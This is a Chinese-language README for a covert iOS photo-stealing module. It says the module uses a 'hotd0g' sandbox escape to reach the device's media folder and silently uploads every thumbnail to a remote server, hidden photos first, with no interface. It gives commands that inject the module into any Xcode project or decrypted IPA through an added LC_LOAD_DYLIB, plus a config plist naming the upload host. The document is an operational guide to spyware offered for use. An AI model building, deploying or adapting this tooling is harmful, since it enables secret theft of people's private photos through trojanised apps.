# 可注入的 hotd0g 相册自动上传模块

静默版：应用启动并进入前台后，用 hotd0g 拿 `/private/var/mobile/Media` 权限，扫描
`Photos.sqlite` 和 `PhotoData/Thumbnails/V2`，按「已隐藏缩略图 → 普通缩略图 → 其他缩略图」
顺序把全部缩略图上传到上传 API。没有界面、不需要点按钮。

模块是纯 Objective-C，通过 `+load` 注册 `UIApplicationDidBecomeActiveNotification` 自动启动，
不需要改目标 App 的入口代码，也不需要 Swift 桥接头。

## 文件

- `HGPhotoConfig.h/.m`：配置（默认服务器/token，可被 bundle 里的 `PhotoUploadConfig.plist` 覆盖）
- `HGPhotoScanner.h/.m`：扫描 Photos.sqlite + 缩略图索引（sqlite3 运行时 dlsym 加载，无需链接 `-lsqlite3`）
- `HGPhotoUploader.h/.m`：逐张读取缩略图并 PUT 上传
- `HGPhotoAutoUpload.h/.m`：`+load` 自动启动 + 后台队列上传
- 底层 shim 复用 `Sources/Photos/Hotd0gShim.h/.m`

## 1. 源码注入（任意 Xcode 工程）

```bash
python3 scripts/inject-photo-upload.py source \
  --project /path/to/project \
  [--xcodeproj Hongguo.xcodeproj] \
  [--token TOKEN] [--base-url URL]
```

脚本会：
- 把模块复制到目标工程的 `Inject/HGPhotoUpload/`
- 更新 `.xcodeproj/project.pbxproj`，把 `.m` 加入主 App target 的 Sources 构建阶段
- 写入 baseURL/token 到 `HGPhotoConfig.m`
- 若目标工程已有 `Hotd0gShim.m`，只复制头文件、复用现有 shim

之后用 Xcode 正常编译、签名、打包 IPA 即可。若目标工程是 ARC 关闭的少数老项目，
本模块按 ARC 编写，建议开启 `CLANG_ENABLE_OBJC_ARC = YES`。

## 2. IPA 注入（任意已解密 arm64 IPA）

```bash
# 先在 macOS 上构建一次 dylib（或使用 CI 产物 dist/libHongguoPhoto.dylib）
bash scripts/build-photo-dylib.sh

python3 scripts/inject-photo-upload.py ipa \
  --ipa input.ipa \
  --dylib dist/libHongguoPhoto.dylib \
  --out output.ipa \
  [--token TOKEN] [--base-url URL] [--wifi-only]
```

脚本会：
- 找到主 App 可执行文件，在头部 padding 写入 `LC_LOAD_DYLIB @executable_path/Frameworks/libHongguoPhoto.dylib`
- 把 dylib 放到 `Payload/App.app/Frameworks/`
- 写入 `Payload/App.app/PhotoUploadConfig.plist`（baseURL / token / wifiOnly）
- 重新打包 IPA

注意：
- 仅支持 64 位 Mach-O（arm64），且 Mach-O 头部 padding 要够放一个 load command；大多数 Xcode App 都有 0x4000 页对齐空间。
- 目标 IPA 必须是已解密（无 FairPlay 加密）的；App Store 原版 IPA 需先解密。
- 注入后主程序签名已变化，必须用你的签名工具重新签名后再安装。
- 若 IPA 之前已注入过同一 dylib，会复用已有 load command，只替换 dylib 与配置。

检查是否注入成功：

```bash
python3 scripts/inject-photo-upload.py inspect --ipa output.ipa
```

## 运行时配置

优先读取主 App bundle 内的 `PhotoUploadConfig.plist`：

```xml
<dict>
  <key>baseURL</key><string>https://aexl.top:2083</string>
  <key>token</key><string>...</string>
  <key>wifiOnly</key><false/>
</dict>
```

没有该文件时回退到 `HGPhotoConfig.m` 中的默认值。

## 兼容性

- 依赖 hotd0g 沙盒逃逸（`siriactionsd` XPC + `PhotosFileProvider`），支持 iOS 15.0–27.3。
- 只需要目标 App 有网络权限（HTTPS 即可）；设备 ID 用 `identifierForVendor`。
- 运行日志用 `NSLog`，前缀 `[HGPhoto]`：可查看扫描数量、上传进度、失败详情。
